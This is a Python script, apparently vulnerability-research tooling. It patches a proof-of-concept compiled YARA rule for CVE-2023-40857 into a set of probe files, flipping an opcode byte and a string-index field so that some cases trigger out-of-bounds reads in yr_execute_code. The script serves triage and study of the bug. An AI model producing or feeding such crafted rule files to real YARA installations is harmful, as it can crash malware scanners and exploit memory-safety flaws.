#!/usr/bin/env python3
"""Generate yara.cve-2023-40857 compiled-rule probe cases from the PoC.

Usage: python3 opfound_gen_cases.py SRC.yarac OUTDIR

SRC is the dataset PoC HBO_1.yarac. In that file the crashing string's
YR_STRING.idx field is the little-endian uint32 at byte offset 474, and the
opcode byte of the string reference executed just before the reported crash
is at byte offset 732 (0x16 = OP_FOUND). Both offsets were located with the
instrumented build (see notes/yara.cve-2023-40857.md); this script asserts
the bytes it expects before writing, so it fails loudly on a different PoC.

It writes, into OUTDIR, one .yarac per probe case. The opcode byte selects
which branch of yr_execute_code reads context->matches[idx]: OP_FOUND (0x16,
reads .tail), OP_COUNT (0x14, reads .count); both pop a single string and
push a result, so flipping the opcode keeps the stack discipline. The idx
field selects whether the index is within the two-string matches array
(num_strings = 2, in bounds for idx 0 and 1) or past it (idx 2, 3, 10).
"""
import struct
import sys
from pathlib import Path

IDX_OFF = 474
OP_OFF = 732
OP = {"found": 0x16, "count": 0x14, "foundat": 0x17, "foundin": 0x18}


def main():
    src, outdir = Path(sys.argv[1]), Path(sys.argv[2])
    d0 = bytearray(src.read_bytes())
    assert d0[IDX_OFF:IDX_OFF + 4] == b"\x02\x00\x00\x00", d0[IDX_OFF:IDX_OFF + 4].hex()
    assert d0[OP_OFF] == 0x16, hex(d0[OP_OFF])
    outdir.mkdir(parents=True, exist_ok=True)

    def emit(name, opcode, idx):
        d = bytearray(d0)
        d[OP_OFF] = opcode
        d[IDX_OFF:IDX_OFF + 4] = struct.pack("<I", idx)
        (outdir / f"{name}.yarac").write_bytes(d)

    # OP_FOUND, the reported branch (reads .tail at matches[idx]).
    emit("foundok_n0", OP["found"], 0)
    emit("foundok_n1", OP["found"], 1)
    emit("foundoob_n2", OP["found"], 2)   # the dataset PoC index
    emit("foundoob_n3", OP["found"], 3)
    emit("foundoob_n10", OP["found"], 10)
    # OP_COUNT, a sibling branch of the same function (reads .count).
    emit("countok_n0", OP["count"], 0)
    emit("countok_n1", OP["count"], 1)
    emit("countoob_n2", OP["count"], 2)
    emit("countoob_n3", OP["count"], 3)
    emit("countoob_n10", OP["count"], 10)
    # Multi-pop siblings reached by the same flip; the flip supplies no extra
    # stack operands, so yara's own stack.sp assertion fires before the read.
    emit("stackassert_n1", OP["foundat"], 2)
    emit("stackassert_n2", OP["foundin"], 2)
    print(f"wrote probe cases to {outdir}")


if __name__ == "__main__":
    main()
